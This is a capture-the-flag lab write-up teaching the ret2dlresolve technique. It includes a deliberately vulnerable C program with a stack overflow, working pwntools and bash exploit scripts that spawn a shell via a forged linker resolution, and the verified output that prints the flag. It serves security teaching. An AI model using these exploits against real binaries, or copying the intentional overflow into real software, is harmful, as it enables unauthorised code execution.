# ret2dlresolve

> **Category:** PWN · ROP · **Difficulty:** Advanced · **Owner:** P3 · **Lab demo:** `solves/s20_ret2dlresolve.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [ret2libc (leak libc, return to system)](../ret2libc/README.md) · [GOT overwrite](../got-overwrite/README.md) · [ROP chains (ret2syscall)](../rop-chains/README.md)
> **Practice first:** exercise P20 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** Lazy binding resolves imported functions on first call through `_dl_runtime_resolve`. Forged relocation, symbol and string entries make it resolve any libc function, such as system, without a leak.
- **Objective:** Write fake ELF structures into memory and invoke the resolver with a fake relocation index.
- **Concepts:** PLT0, Elf64_Rela/Elf64_Sym, .dynstr, lazy binding.
- **Typical difficulty:** Advanced (pwntools automates it).

## Recognition

- No output functions to leak libc (only `read`).
- Partial RELRO, no PIE (or a PIE leak).
- Large overflow.

## Prerequisites

- `readelf -d`: no `BIND_NOW` flag means lazy binding.
- A writable area at a known address (.bss) and a way to write into it (call read).

## Tools

| Tool | When / why | Key command |
|---|---|---|
| pwntools `Ret2dlresolvePayload` | Builds the fake structures and index | `Ret2dlresolvePayload(elf, 'system', ['/bin/sh'])` |
| readelf | Check lazy binding and tables | `readelf -d chall` |
| ROPgadget / ropper | List gadgets | `ROPgadget --binary ./chall \| grep 'pop rdi'` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)

## Solving workflow

1. Confirm partial RELRO / lazy binding and find gadgets for read's arguments.
2. Stage 1 chain: read(0, data_addr, len(payload)); then jump to PLT0 with the fake index.
3. Send the overflow, then the fake structures.
4. Use the shell.

**If that fails:**
- Any output function → plain ret2libc is simpler.
- Full RELRO → not possible this way.

## Worked example (verified in the local lab)

A binary that only imports `read()`, with lazy binding and argument gadgets.

Challenge files (`public/20/`): `20_ret2dlresolve.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/20_ret2dlresolve.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/20_ret2dlresolve.c`_

```c
#include <unistd.h>
/* ret2dlresolve: no output functions to leak libc, only read(). With lazy binding (partial RELRO, no PIE)
   the dynamic linker can be tricked into resolving system() from fake structures we write into .bss.
   gcc >= 12 emits no __libc_csu_init, so (like many CTF binaries) we ship argument gadgets. */
void gadgets(void) { __asm__("pop %rdi; ret; pop %rsi; ret; pop %rdx; ret"); }
void vuln(void) {
    char buf[32];
    read(0, buf, 0x200);                                                            /* BUG */
}
int main(void) { vuln(); return 0; }
```
<!-- END lab-source src/20_ret2dlresolve.c -->

<!-- BEGIN demo-code s20 -->
_File: `challenges/pwn/scripts/lab/solves/s20_ret2dlresolve.py`_

```python
"""20 ret2dlresolve: no leak possible, so ask the dynamic linker to resolve system() for us. Stage 1 reads fake
relocation/symbol/string structures into .bss; stage 2 jumps to the PLT resolver with a fake reloc index."""
from common import chall, start, step, show, done, find_flag, protections, buffer_offset
from pwn import ROP, Ret2dlresolvePayload

elf, path, _ = chall("20")
show("protections", protections(elf))
off = buffer_offset(path)
dl = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
show("fake structures at", hex(dl.data_addr))
rop = ROP(elf)
rop.raw(rop.find_gadget(["ret"])[0])           # stack alignment for system()
rop.read(0, dl.data_addr, len(dl.payload))      # stage 1: our fake structures into .bss
rop.ret2dlresolve(dl)                           # stage 2: _dl_runtime_resolve(link_map, fake index)
print(rop.dump())
step("Send the overflow (padded to the full read size), then the fake structures")
_, io = start("20")
io.send((b"A" * off + rop.chain()).ljust(0x200, b"\x00"))
io.send(dl.payload)
io.sendline(b"cat flag.txt; exit")
out = io.recvall(timeout=3)
show("shell output", out)
done(find_flag(out))
```
<!-- END demo-code s20 -->

Output of the verified run:

<!-- BEGIN demo-output s20 -->
```text
$ python3 solves/s20_ret2dlresolve.py
protections: arch=amd64 RELRO=Partial canary=False NX=True PIE=False
    disassembly: 401153:	lea    rax,[rbp-0x20]  ->  buffer at rbp-0x20
    fake structures at: 0x404e00
0x0000:         0x40101a ret
0x0008:         0x401142 pop rdx; ret
0x0010:             0x50 [arg2] rdx = 80
0x0018:         0x401140 pop rsi; ret
0x0020:         0x404e00 [arg1] rsi = 4214272
0x0028:         0x40113e pop rdi; ret
0x0030:              0x0 [arg0] rdi = 0
0x0038:         0x401044 read
0x0040:         0x40113e pop rdi; ret
0x0048:         0x404e48 [arg0] rdi = 4214344
0x0050:         0x401020 [plt_init] system
0x0058:            0x30e [dlresolve index]
[*] Send the overflow (padded to the full read size), then the fake structures
    shell output: b'FLAG{the_linker_resolves_system_for_us}\n'
[+] FLAG: FLAG{the_linker_resolves_system_for_us}
```
<!-- END demo-output s20 -->

**Why it works:** the resolver trusts the relocation index; our fake entry names `system`, so it resolves and calls system('/bin/sh').

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s20 -->
_File: `challenges/pwn/scripts/lab/solves/s20_ret2dlresolve.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 20 ret2dlresolve: readelf shows lazy binding (no BIND_NOW) and the relocation tables; building fake
# Elf64_Rela/Sym/strings by hand is error-prone, so pwntools' Ret2dlresolvePayload writes the payload file.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=20; cd ../public/$N
readelf -d chall | grep -E 'BIND_NOW|FLAGS|JMPREL|SYMTAB|STRTAB' || echo "[*] no BIND_NOW flag: lazy binding"
echo "[*] imported functions: $(nm -D chall | awk '$1=="U"{print $2}' | tr '\n' ' ')"
python3 - > /tmp/p20.bin <<'PY'
import sys
from pwn import ELF, ROP, Ret2dlresolvePayload, context
context.arch, context.log_level = "amd64", "error"
elf = ELF("chall", checksec=False)
dl = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
rop = ROP(elf)
rop.raw(rop.find_gadget(["ret"])[0]); rop.read(0, dl.data_addr, len(dl.payload)); rop.ret2dlresolve(dl)
sys.stdout.buffer.write((b"A" * 0x28 + rop.chain()).ljust(0x200, b"\0") + dl.payload)
PY
{ cat /tmp/p20.bin; sleep 0.3; echo 'cat flag.txt; exit'; } | ./chall | tee /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
```
<!-- END demo-kali s20 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s20 -->
```text
$ bash solves/s20_ret2dlresolve.sh
0x0000000000000005 (STRTAB)             0x400430
 0x0000000000000006 (SYMTAB)             0x4003d0
 0x0000000000000017 (JMPREL)             0x4004e0
[*] imported functions: __libc_start_main@GLIBC_2.34 read@GLIBC_2.2.5 
FLAG{the_linker_resolves_system_for_us}
[+] FLAG: FLAG{the_linker_resolves_system_for_us}
```
<!-- END demo-kali-output s20 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Sending the second stage in the same write as the overflow without padding the first read to its full size.
- Stack misaligned for system (add a `ret`).

### Advanced techniques and variations

- 32-bit version differs (Elf32_Rel, no VERSYM issues).
- Manual construction for understanding: read pwntools' source.

## Quick reference

| Clue / situation | First action |
|---|---|
| Only read() imported, partial RELRO | ret2dlresolve |
